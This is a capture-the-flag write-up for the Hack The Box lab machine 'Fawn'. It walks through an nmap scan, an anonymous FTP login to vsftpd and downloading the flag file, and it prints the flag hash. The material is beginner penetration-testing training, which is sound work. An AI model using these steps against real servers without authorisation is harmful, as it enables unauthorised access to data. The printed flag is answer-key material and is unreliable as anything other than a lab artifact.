# Fawn

**Platform:** Hack The Box (Starting Point)
**Difficulty:** Very Easy
**OS:** Linux (Unix)
**Tags:** `FTP` `anonymous-login` `enumeration`
**Date:** 2026-12-01

---

## Summary

Fawn is a Starting Point machine that introduces FTP enumeration and exploitation of anonymous login. The target runs vsftpd 3.0.3 with anonymous access enabled, allowing direct file retrieval without credentials.

---

## Enumeration

### Port Scan

```bash
nmap -sV -sC -p- 10.129.145.37
```

**Results:**
- **Port 21/tcp** — FTP (vsftpd 3.0.3)
  - Anonymous FTP login allowed
  - `ftp-anon: Anonymous FTP login allowed`
- **Service Info:** OS: Unix

The nmap scan immediately reveals the attack vector: FTP with anonymous login enabled. No other ports are open.

### Service Enumeration

Checking FTP anonymous login capability:

```bash
ftp -? 
```

The `-a` flag enables automatic anonymous login. Alternatively, you can connect and manually type `anonymous` as the username with a blank password.

---

## Foothold

Connected to the FTP server using anonymous login:

```bash
ftp 10.129.145.37
```

- **Username:** anonymous
- **Password:** (blank)
- **Response:** `230 Login successful.`

Listed files on the server:

```bash
ftp> ls
```

Found `flag.txt` (32 bytes, dated Jun 04 2021).

Downloaded the flag:

```bash
ftp> get flag.txt
```

```
226 Transfer complete.
32 bytes received in 00:00 (4.20 KiB/s)
```

Read the flag locally:

```bash
cat flag.txt
```

---

## Flag

```
root: 035db21c881520061c53e0536e44f815
```

---

## Lessons Learned

- **FTP anonymous login** is a common misconfiguration — always check for it during enumeration (`nmap` script `ftp-anon` detects it automatically with `-sC`)
- **FTP basic commands:** `ls` to list files, `get` to download, `put` to upload, `cd` to change directory
- **vsftpd** (Very Secure FTP Daemon) is one of the most common FTP servers on Linux — despite the name, misconfigurations like anonymous access still happen
- **Port 21** is the default FTP port — when you see it open, always try anonymous login before brute-forcing credentials
